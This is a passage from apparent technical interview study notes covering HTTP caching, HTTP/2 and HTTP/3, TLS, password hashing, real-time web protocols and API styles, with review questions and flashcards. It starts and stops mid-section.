- `If-None-Match: "a1b2c3"` (preferred, exact).
- `If-Modified-Since: Tue, 08 Dec 2026 10:00:00 GMT`.

A weak ETag (`W/"a1b2c3"`) means "semantically equivalent", for example the same content with different compression.

## Worked example: revalidation

```text
1) GET /api/profile
   <- 200 OK, ETag: "v7", Cache-Control: no-cache, body 40 KB

2) Later, the cache revalidates:
   GET /api/profile
   If-None-Match: "v7"
   <- 304 Not Modified (no body)          cache reuses its 40 KB copy

3) After the profile changes:
   GET /api/profile
   If-None-Match: "v7"
   <- 200 OK, ETag: "v8", new body
```

Step 2 still costs a round trip but saves bandwidth and server rendering.

## The standard strategy for web apps

- HTML: `Cache-Control: no-cache` so users always get the latest entry point (cheap 304s when unchanged).
- Static assets with content hashes in the filename (`app.3f9a1c.js`): `Cache-Control: public, max-age=31536000, immutable`. When the code changes, the filename changes, so the cache never needs invalidating. This is cache busting.
- Personal API responses: `private` with short max-age or `no-cache`; secrets and banking pages: `no-store`.

## Vary

A URL may produce different responses depending on request headers. `Vary: Accept-Encoding` tells caches to store separate copies for gzip and brotli clients. `Vary: Cookie` effectively disables shared caching because every user's cookie differs.

## Conditional requests for writes

The same validators enable optimistic concurrency. A client sends `PUT /doc/5` with `If-Match: "v7"`. If someone else updated it to v8 first, the server responds 412 Precondition Failed instead of silently overwriting (the lost update problem).

## CDN caching

A CDN is a network of shared caches (edges) close to users. Key ideas:

- Cache key: what identifies a cached object, usually host + path + query string, optionally some headers. Including unnecessary query params (tracking tags) fragments the cache and lowers hit ratio.
- TTL: from `s-maxage`, `max-age`, or CDN-side rules.
- Invalidation (purge): explicitly removing objects, which is slower and more error-prone than fingerprinted URLs.
- Origin shield / tiered caching: edges fetch from a regional mid-tier cache instead of all hitting the origin, protecting it from a thundering herd on a cache miss.
- Hit ratio is the main metric: the fraction of requests served from cache.

## Pitfalls

- Caching personalised responses in a shared cache (marked `public`, or missing `private`), leaking one user's data to another. This has caused real incidents.
- Long max-age on un-fingerprinted URLs: users get stuck with old JS for days.
- Confusing `no-cache` with `no-store`.
- Forgetting `Vary`, so a CDN serves a brotli body to a client that cannot decode it.

### Interview angle

Asked directly ("how does browser caching work?", "ETag vs Last-Modified") and inside system design ("how will you serve static assets?"). The strong answer combines fingerprinted assets with long immutable max-age, `no-cache` HTML, a CDN with a sensible cache key, and ETags for APIs.

### Check yourself
- What is the difference between no-cache and no-store? :: no-cache allows storing but requires revalidation before each use; no-store forbids storing at all.
- What headers does a client send to revalidate, and what is the success response? :: If-None-Match (with the ETag) or If-Modified-Since; the server replies 304 Not Modified with no body if unchanged.
- How do fingerprinted filenames make caching safe? :: The content hash is in the URL, so any change produces a new URL; old URLs can be cached forever with immutable.
- What does s-maxage do? :: Sets the freshness lifetime for shared caches like CDNs, overriding max-age there.
- How do ETags help prevent lost updates? :: The client sends If-Match with the ETag it read; the server returns 412 if the resource changed meanwhile.

### Flashcards
- Freshness vs validation :: Fresh responses are reused without contacting the server; stale ones are revalidated with a conditional request.
- ETag :: Opaque version identifier for a response, used with If-None-Match (caching) and If-Match (concurrency).
- 304 Not Modified :: Response to a conditional request when the cached copy is still valid; carries no body.
- Cache-Control: private :: Only the end user's browser may cache the response, not CDNs or proxies.
- immutable directive :: Tells browsers not to revalidate the resource during its freshness lifetime, even on reload.
- Vary header :: Lists request headers that change the response, so caches keep separate copies per value.
- Origin shield :: Mid-tier CDN cache that consolidates edge misses so the origin sees fewer requests.
- CDN cache key :: Attributes that identify a cached object, usually host, path, and query string, sometimes selected headers.

# HTTP/2 and HTTP/3 (QUIC)
<!-- mins: 11 | tags: networks, http2, http3, quic -->

## The problem

A modern page loads 50 to 200 resources. HTTP/1.1 handles one request at a time per connection, so browsers open about 6 connections per origin and requests still queue. Each connection pays its own handshakes and slow start, and headers (cookies, user agent) are resent uncompressed on every request, often 500 bytes to 2 KB each.

HTTP/2 (2015) fixes the HTTP-level problems. HTTP/3 (2022) fixes the TCP-level ones.

## HTTP/2: same semantics, new wire format

Methods, status codes, and headers mean exactly the same as in HTTP/1.1. What changes is how they are encoded and transported.

### Binary framing

Messages are split into binary frames (HEADERS, DATA, SETTINGS, WINDOW_UPDATE, RST_STREAM, PING, GOAWAY). Binary is faster and less ambiguous to parse than text.

### Streams and multiplexing

One TCP connection carries many streams in parallel. Each request-response pair is a stream with an ID (client-initiated streams use odd numbers). Frames from different streams interleave freely on the wire:

```text
TCP connection:
[H s1][H s3][D s3][D s1][H s5][D s1][D s5][D s3] ...
 H = HEADERS frame, D = DATA frame, s = stream ID
```

A slow response no longer blocks others at the HTTP level, so one connection per origin is enough. That means one handshake, one warmed-up congestion window, and no need for domain sharding (which actually hurts in HTTP/2).

A client can cancel a single stream with RST_STREAM without closing the connection. Each stream also has its own flow-control window.

### HPACK header compression

Headers are highly repetitive across requests. HPACK compresses them with:

- A static table of 61 common header fields (e.g. `:method: GET` is index 2).
- A dynamic table per connection: headers sent once can later be referenced by index. The second request's 400-byte cookie costs one or two bytes.
- Huffman coding for literal strings.

Generic gzip of headers was not used because of the CRIME attack: compression ratios leaked secrets like cookies. HPACK is designed to resist that.

HTTP/2 also introduced pseudo-headers (`:method`, `:path`, `:scheme`, `:authority`, `:status`) replacing the request and status lines.

### Server push and prioritisation

Server push let the server send resources before they were requested. In practice it often pushed things the browser already had cached, and major browsers removed support. Early hints (103 status) are the modern replacement. The original priority tree was complex and poorly implemented; a simpler priority scheme (urgency plus incremental) replaced it.

### HTTP/2 in practice

Browsers only use HTTP/2 over TLS, negotiated via ALPN (`h2`). It is also the transport for gRPC.

## The remaining problem: TCP head-of-line blocking

All HTTP/2 streams share one TCP byte stream. One lost packet stalls every stream until it is retransmitted. On lossy mobile networks, HTTP/2 can perform worse than HTTP/1.1 with 6 connections, because a loss now blocks everything instead of one-sixth of the traffic.

Fixing this inside TCP is impractical: TCP is implemented in OS kernels and inspected by middleboxes everywhere, so changes take a decade to deploy.

## QUIC and HTTP/3

QUIC is a new transport protocol running over UDP, implemented in user space (in the browser and server libraries), so it can evolve quickly. HTTP/3 is HTTP mapped onto QUIC.

```text
HTTP/1.1, HTTP/2        HTTP/3
      HTTP                HTTP/3
      TLS                 QUIC (includes TLS 1.3, streams, reliability,
      TCP                       congestion control)
      IP                  UDP
                          IP
```

Key features:

1. Independent streams. QUIC handles reliability and ordering per stream. A lost packet only stalls the streams whose data it carried.
2. Faster handshakes. Transport and TLS 1.3 handshakes are combined: 1 RTT for a new connection (versus 2 for TCP + TLS 1.3), and 0-RTT for resumption, where the client sends the request in its very first flight.
3. Always encrypted. Almost all of the header is encrypted too, so middleboxes cannot ossify the protocol by depending on its fields.
4. Connection migration. Connections are identified by a connection ID, not the 5-tuple. When your phone switches from Wi-Fi to cellular (new IP), the connection survives.
5. Better loss recovery. Packet numbers always increase, even for retransmissions, removing TCP's ambiguity about which copy an ACK refers to.
6. QPACK replaces HPACK, since HPACK assumed in-order delivery of headers.

How does a browser know a server supports HTTP/3? The server advertises it over an HTTP/2 or HTTP/1.1 response with `Alt-Svc: h3=":443"`, or via a DNS HTTPS record. If UDP is blocked (some corporate networks), the browser falls back to TCP.

## 0-RTT caveat

0-RTT data can be replayed by an attacker who captures and resends it. Servers must only accept idempotent requests (like GET) in 0-RTT, or use replay protection.

## Comparison

| | HTTP/1.1 | HTTP/2 | HTTP/3 |
|---|---|---|---|
| Transport | TCP | TCP | QUIC over UDP |
| Format | Text | Binary frames | Binary frames |
| Parallelism | ~6 connections, one request at a time each | Many streams on one connection | Many independent streams |
| Header compression | None | HPACK | QPACK |
| HOL blocking | HTTP and TCP level | TCP level only | None across streams |
| Handshake (new, with TLS 1.3) | 2 RTT | 2 RTT | 1 RTT (0-RTT resumed) |
| Connection migration | No | No | Yes |

## Costs of QUIC

- More CPU per byte: user-space processing and less mature hardware offload for UDP.
- Some networks block or throttle UDP.
- Harder for operators to observe and debug, since headers are encrypted.

## Pitfalls

- Saying HTTP/2 removes all head-of-line blocking. It removes it at the HTTP layer only.
- Saying HTTP/3 is "unreliable because UDP". QUIC is fully reliable; UDP is just the envelope.
- Keeping HTTP/1.1-era hacks (domain sharding, sprite sheets, inlining everything) under HTTP/2; they can hurt.

### Interview angle

Typical: "what did HTTP/2 improve?", "why HTTP/3 over UDP?", "what is head-of-line blocking?". Tell it as a story: HTTP/1.1 had HTTP-level HOL, HTTP/2 multiplexed but hit TCP-level HOL, QUIC moved streams into the transport.

### Check yourself
- What is multiplexing in HTTP/2? :: Many concurrent request-response streams interleaved as frames over a single TCP connection.
- How does HPACK reduce header size? :: A static table of common headers, a per-connection dynamic table of previously sent headers referenced by index, and Huffman coding.
- Why does HTTP/3 use UDP instead of TCP? :: To implement per-stream reliability without TCP head-of-line blocking, and evolve in user space, since TCP is fixed in kernels and middleboxes.
- What is QUIC connection migration? :: Connections are identified by connection IDs, so they survive a client IP change such as Wi-Fi to cellular.
- Why must 0-RTT data be idempotent? :: An attacker can replay 0-RTT data, so it must be safe to process more than once.

### Flashcards
- HTTP/2 stream :: An independent bidirectional sequence of frames for one request-response exchange within a connection.
- HPACK :: HTTP/2 header compression using static and dynamic tables plus Huffman coding.
- HTTP/2 server push status :: Largely abandoned; browsers removed it, and 103 Early Hints is the replacement.
- QUIC :: Encrypted, multiplexed, reliable transport over UDP with built-in TLS 1.3; the basis of HTTP/3.
- QPACK :: HTTP/3 header compression adapted for out-of-order delivery.
- Alt-Svc header :: Lets a server advertise an alternative protocol endpoint, e.g. h3 on port 443.
- HTTP/3 new-connection handshake cost :: 1 RTT including TLS; 0-RTT on resumption.

# TLS and HTTPS
<!-- mins: 13 | tags: networks, tls, https, crypto, certificates -->

## The problem

Plain HTTP is readable and modifiable by anyone on the path: the cafe Wi-Fi, your ISP, any router. TLS provides three guarantees:

1. Confidentiality: eavesdroppers see only ciphertext.
2. Integrity: tampering is detected.
3. Authentication: you are really talking to `bank.com`, not an impostor.

HTTPS is simply HTTP sent inside a TLS connection.

## Symmetric vs asymmetric cryptography

Symmetric: one shared key both encrypts and decrypts. Fast (AES runs at gigabytes per second with hardware support). Modern ciphers like AES-GCM and ChaCha20-Poly1305 are AEAD: they encrypt and authenticate in one step. Problem: how do two strangers agree on a key over a wiretapped line?

Asymmetric (public-key): a key pair. Data encrypted with the public key can only be decrypted with the private key, and a signature made with the private key can be verified by anyone with the public key. Examples: RSA, ECDSA, Ed25519. Problem: roughly 100 to 1000 times slower.

TLS uses both: asymmetric crypto to authenticate and agree on keys, then symmetric crypto for all the actual data.

## Key exchange: Diffie-Hellman intuition

Paint-mixing analogy: both parties start with a public common colour. Each adds a secret colour and sends the mix. Each then adds their own secret to the other's mix. Both end with the same final colour; an eavesdropper who saw only the two mixes cannot unmix them.

TLS uses elliptic-curve Diffie-Hellman with fresh (ephemeral) keys per connection: ECDHE. Neither side ever sends the shared secret.

But DH alone does not prove who you are talking to: a man-in-the-middle could do a separate DH with each side. That is what certificates solve.

## Certificates and certificate authorities

A certificate (X.509) binds a public key to a domain name. It contains the subject and Subject Alternative Names (domains it is valid for), the public key, validity dates, the issuer, and the issuer's signature over all of that.

Chain of trust:

```text
Root CA (self-signed, preinstalled in OS/browser trust store)
   signs
Intermediate CA
   signs
Leaf certificate for www.example.com (sent by the server)
```

The server sends its leaf plus intermediates. The browser checks:

1. Each signature in the chain verifies, ending at a trusted root.
2. The requested hostname matches a SAN entry.
3. The current date is within the validity period.
4. The certificate is not revoked (OCSP, CRLs, or OCSP stapling where the server attaches a fresh signed status).

Crucially, the certificate is public; anyone can send it. What proves identity is that the server can sign with the matching private key during the handshake.

Roots sign intermediates rather than leaves directly so the root's private key can stay offline. CAs verify domain control (e.g. via ACME challenges, as Let's Encrypt does) before issuing.

## TLS 1.3 handshake, step by step

```text
Client                                              Server
ClientHello
  + supported cipher suites, TLS versions
  + key_share (client ECDHE public key)
  + SNI (hostname), ALPN (h2, http/1.1)
  + client random                --------->
                                             ServerHello
                                               + chosen cipher suite
                                               + key_share (server ECDHE public key)
                         [both now compute the shared secret; all below is encrypted]
                                             EncryptedExtensions (e.g. ALPN choice)
                                             Certificate (chain)
                                             CertificateVerify (signature over the
                                               handshake transcript with private key)
                                 <---------  Finished (MAC over transcript)
Verify chain, hostname, signature
Finished                         --------->
Application data (HTTP request)  <-------->  Application data
```

Why each piece exists:

- The key shares give both sides the same secret without transmitting it (ECDHE). Keys for the session are derived from it with HKDF.
- CertificateVerify signs the whole handshake transcript, proving the server owns the certificate's private key and that it saw the same messages (no tampering or downgrade).
- Finished messages are MACs over the transcript with the new keys, confirming both sides derived identical keys.

Total: 1 RTT before the client sends its request. TLS 1.2 needed 2 RTTs. With session resumption via a pre-shared key, TLS 1.3 supports 0-RTT data (with the replay caveat).

## What TLS 1.3 removed

Static RSA key exchange, CBC-mode ciphers, RC4, SHA-1, compression, and renegotiation. Fewer options means fewer downgrade and misconfiguration attacks. The certificate is also now encrypted.

## Forward secrecy

With old static RSA key exchange, the client encrypted the session secret with the server's long-term public key. If that private key leaked years later, an attacker who had recorded traffic could decrypt all of it.

With ephemeral DH, each session's keys come from throwaway DH keys that are deleted afterwards. The long-term key only signs; it never decrypts. Stealing it later does not reveal past sessions. TLS 1.3 makes forward secrecy mandatory.

## mTLS

Normal TLS authenticates only the server. In mutual TLS, the server also requests a client certificate, and the client proves ownership of its private key. Used for service-to-service authentication in zero-trust networks and service meshes (Istio, Linkerd issue certificates to every service automatically), and for high-security B2B APIs.

## What HTTPS does not hide

- Your IP and the server's IP.
- The hostname in SNI (unless Encrypted Client Hello is used) and in plain DNS queries (unless DoH or DoT).
- Traffic sizes and timing.

It hides paths, query strings, headers, cookies, and bodies.

## Pitfalls

- "HTTPS encrypts with the server's public key." Not in TLS 1.3: the public key is used to verify a signature; bulk data uses symmetric keys from ECDHE.
- "A padlock means the site is trustworthy." It only means the connection is to whoever controls that domain; phishing sites have valid certificates too.
- Disabling certificate verification in code (`verify=False`) to fix an error. That removes authentication entirely and allows MITM.

### Interview angle

"How does HTTPS work?" Explain the three goals, the hybrid crypto idea, certificates and chain of trust, then the TLS 1.3 handshake. Common follow-ups: forward secrecy, what a MITM would need to succeed (a certificate trusted by your device for that domain), TLS termination at load balancers, and mTLS for microservices.

### Check yourself
- Why does TLS use both asymmetric and symmetric crypto? :: Asymmetric solves authentication and key agreement but is slow; symmetric is fast for bulk data once a shared key exists.
- What four things does a browser check about a server certificate? :: Chain of signatures to a trusted root, hostname matches SAN, within validity dates, not revoked.
- What proves the server actually owns the certificate in TLS 1.3? :: CertificateVerify: a signature over the handshake transcript made with the certificate's private key.
- What is forward secrecy and how does TLS 1.3 achieve it? :: Past sessions stay secure even if the long-term key later leaks; achieved by ephemeral ECDHE keys per session, with the long-term key only signing.
- How many round trips does a full TLS 1.3 handshake take, versus TLS 1.2? :: 1 RTT for TLS 1.3, 2 RTTs for TLS 1.2.

### Flashcards
- Three guarantees of TLS :: Confidentiality, integrity, and server (optionally client) authentication.
- ECDHE :: Elliptic-curve Diffie-Hellman with ephemeral keys; derives a shared secret without sending it, giving forward secrecy.
- Certificate chain :: Leaf signed by intermediate, intermediate signed by a root CA in the client's trust store.
- SAN :: Subject Alternative Name: the list of hostnames a certificate is valid for.
- OCSP stapling :: Server attaches a recent CA-signed revocation status to the handshake so clients need not query the CA.
- mTLS :: Both client and server present certificates and prove key ownership; used for service-to-service auth.
- AEAD :: Authenticated encryption with associated data, e.g. AES-GCM; provides confidentiality and integrity together.
- What HTTPS leaks :: IP addresses, SNI hostname (without ECH), DNS queries (without DoH/DoT), and traffic sizes and timing.

# Hashing vs encryption vs encoding, and password storage
<!-- mins: 9 | tags: security, hashing, encryption, passwords, bcrypt -->

## The problem

These three words are confused constantly, and the confusion leads to real breaches: passwords "encrypted" with a key stored next to them, or tokens "protected" with Base64. Each solves a different problem.

## Encoding: representation, not security

Encoding converts data into another format so it can travel safely through a system. It uses no key and is trivially reversible by anyone.

- Base64: binary to text (`hello` becomes `aGVsbG8=`), used in emails, data URLs, and JWTs.
- URL encoding: `a b&c` becomes `a%20b%26c`.
- UTF-8: Unicode characters to bytes.

Rule: encoding never provides confidentiality.

## Encryption: confidentiality, reversible with a key

Encryption transforms plaintext into ciphertext that only key holders can reverse. Symmetric (AES) or asymmetric (RSA, ECC).

Use it when you need the original data back later: stored credit card numbers, API keys for third-party services, data at rest, data in transit (TLS). The security depends entirely on protecting the key, typically in a KMS or HSM, not next to the data.

## Hashing: one-way fingerprint

A hash function maps input of any size to a fixed-size output (SHA-256 gives 256 bits). It is deterministic and cannot be reversed. A cryptographic hash must be:

1. Preimage resistant: given a hash, you cannot find an input producing it.
2. Second-preimage resistant: given an input, you cannot find another with the same hash.
3. Collision resistant: you cannot find any two inputs with the same hash.

A one-bit input change flips about half the output bits (avalanche effect).

MD5 and SHA-1 are broken for collision resistance; do not use them for security. Use SHA-256 or SHA-3.

Uses: integrity checks (file downloads, Git object IDs), content addressing and cache keys, deduplication, signatures (sign the hash). Non-cryptographic hashes (MurmurHash, xxHash) are fast and fine for hash tables and sharding, but not for security.

HMAC combines a secret key with a hash (HMAC-SHA256) to produce a message authentication code: proof the message came from someone with the key and was not modified. Webhook signatures and HS256 JWTs use it.

## Summary table

| | Encoding | Encryption | Hashing |
|---|---|---|---|
| Purpose | Format compatibility | Confidentiality | Integrity, fingerprinting, verification |
| Reversible | Yes, by anyone | Yes, with the key | No |
| Key | None | Yes | None (HMAC adds one) |
| Example | Base64 | AES-GCM | SHA-256 |

## Password storage

You never need the user's password back; you only need to check whether a login attempt matches. So passwords are hashed, not encrypted. But a plain SHA-256 of the password is still badly wrong.

Why fast hashes fail: a GPU computes billions of SHA-256 hashes per second. After a database leak, an attacker hashes every word in leaked-password lists and every short combination, cracking most real passwords within hours.

Why salts are needed: without a salt, identical passwords give identical hashes, so one crack reveals every user with that password, and precomputed tables (rainbow tables) work. A salt is a random value (16 bytes or more) generated per user and stored next to the hash: `hash = H(salt + password)`. Salts are not secret; their job is to make every hash unique so precomputation and batch cracking fail.

Why slow hashes are needed: use a deliberately expensive, tunable password hashing function:

- Argon2id: current recommendation; memory-hard (needs lots of RAM per guess), which cripples GPU and ASIC attacks.
- bcrypt: battle-tested; has a cost factor (each +1 doubles the work). Truncates input at 72 bytes.
- scrypt: memory-hard.
- PBKDF2: iterated HMAC; acceptable with a high iteration count (required in some compliance regimes), but not memory-hard.

Tune cost so one hash takes tens to a few hundred milliseconds on your server. That is unnoticeable at login and catastrophic for an attacker trying billions of guesses.

## Worked example: bcrypt

```text
$2b$12$R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW
 |   |  |                     |
 |   |  22-char salt          31-char hash
 |   cost 12 (2^12 rounds of the key setup)
 algorithm version
```

The salt and cost are embedded, so verification just recomputes with the stored parameters:

```python
import bcrypt
stored = bcrypt.hashpw(b"hunter2", bcrypt.gensalt(rounds=12))  # salt generated and embedded
ok = bcrypt.checkpw(b"hunter2", stored)  # re-hashes with the embedded salt and cost, compares
```

Raising the cost later is simple: when a user logs in successfully, rehash with the new cost.

## Extra layers

- Pepper: a secret added to all passwords, stored outside the database (e.g. in a KMS). A database-only leak is then not enough to start cracking.
- Constant-time comparison of hashes and tokens to avoid timing attacks.
- Rate limiting and lockouts for online guessing; breached-password checks on signup.

## Pitfalls

- "We encrypt passwords." If they can be decrypted, a key leak exposes all of them.
- Using a single global salt, or the username as salt.
- Calling Base64 "encryption".
- Rolling your own crypto. Use vetted libraries.

### Interview angle

Asked as "how would you store passwords?" or "difference between hashing and encryption?". A full answer: salted, slow, memory-hard hash (Argon2id or bcrypt) with tuned cost, unique salt per user, optional pepper, constant-time compare, plus rate limiting.

### Check yourself
- When should data be encrypted rather than hashed? :: When you need the original value back later (e.g. a stored third-party API key); hash when you only need to verify.
- What does a salt defend against, and must it be secret? :: Rainbow tables and cracking identical passwords at once; it need not be secret, only unique and random per user.
- Why is SHA-256 a bad password hash on its own? :: It is designed to be fast, so attackers can test billions of guesses per second on GPUs.
- What makes Argon2id better than bcrypt against GPUs? :: It is memory-hard, requiring a large amount of RAM per guess, which GPUs and ASICs cannot parallelise cheaply.
- What is the difference between a hash and an HMAC? :: An HMAC mixes in a secret key, so only key holders can produce or verify it, giving authenticity as well as integrity.

### Flashcards
- Encoding vs encryption vs hashing :: Encoding is keyless reversible formatting; encryption is reversible with a key; hashing is one-way.
- Collision resistance :: Infeasible to find any two distinct inputs with the same hash.
- Broken hash functions for security :: MD5 and SHA-1 (practical collisions exist).
- Salt :: Random per-user value stored with the password hash, making identical passwords hash differently.
- Pepper :: Secret value added to all passwords before hashing, stored outside the database.
- bcrypt cost factor :: Log2 of the work; each +1 doubles hashing time.
- Recommended password hash today :: Argon2id (memory-hard); bcrypt remains acceptable.
- HMAC :: Keyed hash (e.g. HMAC-SHA256) proving integrity and authenticity of a message.

# Real-time communication: polling, long polling, SSE, WebSockets, WebRTC
<!-- mins: 11 | tags: networks, websockets, sse, polling, webrtc, real-time -->

## The problem

HTTP is request-response: the client asks, the server answers. But chat messages, live scores, notifications, and collaborative editors need the server to push data the moment it happens. Several techniques exist, each trading simplicity against latency and efficiency.

## Short polling

The client asks every N seconds: "anything new?"

```text
Client: GET /messages?since=42   -> 200 []        (nothing)
  ... 5 s later ...
Client: GET /messages?since=42   -> 200 [msg 43]
```

Simple and works everywhere. But latency is up to N seconds, and most requests return nothing, wasting bandwidth and server capacity. With 1 million clients polling every 5 s, that is 200,000 requests per second, mostly empty.

## Long polling

The client sends a request, and the server holds it open until there is new data or a timeout (say 30 s). Once it responds, the client immediately sends a new request.

Latency is near-instant and empty responses are rare. Costs: one held connection per client, reconnection overhead after every message, and tricky ordering (messages arriving between requests must be buffered on the server). Historically used by early Facebook chat and still a common fallback.

## Server-Sent Events (SSE)

A standard way for the server to stream events over one long-lived HTTP response.

```text
GET /events
Accept: text/event-stream

HTTP/1.1 200 OK
Content-Type: text/event-stream

id: 101
event: score
data: {"match":7,"score":"2-1"}

id: 102
data: {"match":7,"score":"3-1"}
```

Browser side: `new EventSource("/events")`. Properties:

- One direction only: server to client. The client sends data with normal HTTP requests.
- Text only (UTF-8). Built-in automatic reconnection; the browser sends `Last-Event-ID` so the server can resume.
- Plain HTTP, so it works through proxies, load balancers, and HTTP/2 multiplexing. Under HTTP/1.1, browsers limit about 6 connections per origin, which caps open SSE streams per site.

Ideal for notifications, live feeds, dashboards, and streaming LLM responses token by token.

## WebSockets

A full-duplex, persistent connection where both sides send messages at any time with tiny framing overhead (2 to 14 bytes per frame).

It starts as an HTTP/1.1 request and upgrades:

```text
GET /chat HTTP/1.1
Host: example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://example.com

HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

The server computes Accept as Base64(SHA-1(key + a fixed GUID)). This is not security; it proves the server really speaks WebSocket and is not a confused HTTP server or cache.

After the 101 response, the same TCP connection carries WebSocket frames: text, binary, ping, pong, close. Client-to-server frames are masked (XORed with a random key) to prevent cache-poisoning attacks on intermediaries. `wss://` runs over TLS, like `https://`.

Security: browsers do not apply CORS to WebSockets. The server must check the `Origin` header itself and authenticate (cookie or token) during the handshake, or any site could open a socket using the victim's cookies (cross-site WebSocket hijacking).

## Scaling WebSockets

- Stateful connections: each server holds connections in memory, so you cannot simply round-robin each message. Load balancers must support long-lived upgraded connections.
- Fan-out across servers: user A is connected to server 1, user B to server 2. Use a pub/sub backplane (Redis pub/sub, Kafka, NATS) so server 1 can publish a message that server 2 delivers.
- Heartbeats (ping/pong) detect dead connections, since idle-timeouts in proxies and NATs silently drop quiet connections.
- Reconnection with resume: clients reconnect with backoff and a last-seen message ID.
- Deploys: draining servers disconnects many users at once; stagger and add jitter to reconnects to avoid a thundering herd.

## WebRTC (brief)

For audio, video, and data directly between browsers (peer to peer), mostly over UDP with SRTP encryption.

- A signalling server (often over WebSocket) exchanges session descriptions (SDP) between peers; WebRTC does not define it.
- ICE finds a working path: STUN lets a peer learn its public IP and port behind NAT; if direct connection fails (symmetric NAT, firewalls), TURN relays the media through a server.
- For group calls, an SFU (selective forwarding unit) server receives each stream and forwards it to others, because full mesh does not scale past a handful of peers.

## When to use which

| Need | Choice |
|---|---|
| Updates every few minutes, simplicity first | Short polling |
| Server to client only: notifications, feeds, LLM token streaming | SSE |
| Two-way, low latency: chat, multiplayer games, collaborative editing | WebSockets |
| Peer-to-peer audio, video, or low-latency data | WebRTC |
| Environments where nothing else works | Long polling fallback |

## Pitfalls

- Choosing WebSockets for one-way notifications: SSE is simpler and plays better with HTTP infrastructure.
- Forgetting idle timeouts on load balancers (often 60 s), which kill quiet sockets without heartbeats.
- Assuming CORS protects WebSocket endpoints.

### Interview angle

Appears in system design ("design WhatsApp", "live comments", "notification system"). Justify the choice, then discuss connection servers, a pub/sub layer for fan-out, presence, heartbeats, and reconnection. For "design Zoom", mention WebRTC, STUN/TURN, and SFUs.

### Check yourself
- How does long polling differ from short polling? :: The server holds the request open until data is available (or a timeout) instead of replying immediately with nothing.
- What status code completes a WebSocket handshake, and which headers request it? :: 101 Switching Protocols; the client sends Upgrade: websocket and Connection: Upgrade with a Sec-WebSocket-Key.
- When is SSE a better choice than WebSockets? :: When data flows only server to client; SSE is plain HTTP with automatic reconnection and simpler infrastructure.
- How do you deliver a message to a user connected to a different WebSocket server? :: Publish through a shared pub/sub backplane (Redis, Kafka, NATS) that the user's server subscribes to.
- What do STUN and TURN do in WebRTC? :: STUN discovers a peer's public address behind NAT; TURN relays traffic when a direct path is impossible.

### Flashcards
- Short polling cost :: Latency up to the poll interval and many empty requests.
- SSE :: Server-Sent Events: one-way server-to-client text stream over HTTP (text/event-stream) with auto-reconnect.
- Last-Event-ID :: Header the browser sends when reconnecting an SSE stream so the server can resume from that event.
- WebSocket :: Full-duplex message protocol over one TCP connection, established via an HTTP Upgrade handshake.
- Sec-WebSocket-Accept :: Base64 of SHA-1 of the client key plus a fixed GUID; proves the server understood the upgrade.
- Cross-site WebSocket hijacking defence :: Validate the Origin header and authenticate during the handshake; CORS does not apply.
- SFU :: Selective forwarding unit: a server that forwards each participant's media to others in group WebRTC calls.

# API styles: REST, gRPC, GraphQL
<!-- mins: 11 | tags: networks, api-design, rest, grpc, graphql -->

## The problem

Once two programs can exchange HTTP messages, they still need conventions: how to name operations, shape data, handle errors, and evolve without breaking clients. REST, gRPC, and GraphQL are three popular answers, each optimised for a different situation.

## REST

REST (Representational State Transfer) is an architectural style, not a protocol. In practice it means modelling your API as resources (nouns) identified by URLs, and acting on them with standard HTTP methods.

Core constraints:

- Client-server separation.
- Stateless: each request carries everything needed (auth token, parameters).
- Cacheable: responses declare whether they can be cached.
- Uniform interface: resources identified by URIs, manipulated through representations (usually JSON), with standard methods and status codes. HATEOAS (responses contain links to next actions) is part of the original definition but rarely implemented.
- Layered system: clients cannot tell whether they talk to the server or a proxy, CDN, or gateway.

### Practical design conventions

```text
GET    /users/42/orders?status=paid&limit=20   list a user's orders
POST   /users/42/orders                        create an order  -> 201 + Location
GET    /orders/981                             fetch one
PATCH  /orders/981                             partial update
DELETE /orders/981                             delete            -> 204
```

- Plural nouns, not verbs (`/orders`, not `/createOrder`). Actions that do not fit CRUD can be sub-resources: `POST /orders/981/cancel`.
- Use status codes properly and return a consistent error body (`{"code": "...", "message": "..."}`).
- Pagination: offset (`?offset=40&limit=20`) is simple but slow on deep pages and skips or duplicates items when data changes. Cursor pagination (`?after=opaque_cursor`) is stable and efficient; preferred for feeds.
- Versioning: in the URL (`/v1/`), or in a header. Prefer additive, backward-compatible changes.
- Idempotency keys for unsafe operations that clients may retry.

Strengths: universal (any language, curl, browsers), human-readable, HTTP caching and CDNs work naturally. Weaknesses: over-fetching (you get the whole user when you need the name), under-fetching (N extra calls to assemble a screen), and loose contracts unless you add OpenAPI.

## gRPC

gRPC is a remote procedure call framework from Google. You call `orderService.GetOrder(req)` as if it were a local function; the framework handles the network.

Contract first, in a `.proto` file:

```text
syntax = "proto3";

service OrderService {
  rpc GetOrder (GetOrderRequest) returns (Order);
  rpc WatchOrders (WatchRequest) returns (stream Order);   // server streaming
}

message GetOrderRequest { int64 id = 1; }
message Order {
  int64 id = 1;
  string status = 2;
  repeated string items = 3;
}
```

The protobuf compiler generates typed client and server code in many languages.

How it works:

- Protocol Buffers: compact binary serialization. Fields are identified on the wire by their numbers (1, 2, 3), not names, so messages are typically several times smaller and faster to parse than JSON.
- Runs over HTTP/2: multiplexing many calls on one connection, and four call types: unary, server streaming, client streaming, bidirectional streaming.
- Deadlines propagate across services, and cancellation works end to end.

Schema evolution: never reuse or change a field number. Adding new fields is safe; old clients ignore unknown fields, and missing fields get defaults. Deleted field numbers should be marked `reserved`.

Strengths: performance, strict contracts, code generation, streaming. Ideal for internal microservice communication. Weaknesses: browsers cannot speak native gRPC (they need gRPC-Web through a proxy), binary payloads are hard to inspect by eye, and HTTP caching does not apply. L7 load balancing is required, because one long-lived HTTP/2 connection would pin all calls to one backend under an L4 balancer.

## GraphQL

GraphQL (from Facebook) exposes a typed schema through a single endpoint. The client sends a query describing exactly the shape it wants:

```text
query {
  user(id: 42) {
    name
    orders(last: 3) {
      id
      total
      items { title }
    }
  }
}
```

The response mirrors that shape: no over-fetching and one round trip instead of three. Writes are mutations; real-time updates are subscriptions (usually over WebSockets).

The server implements resolvers, one function per field. This is great for clients with varied needs (mobile vs web) and for aggregating many backend services behind one API.

Costs and pitfalls:

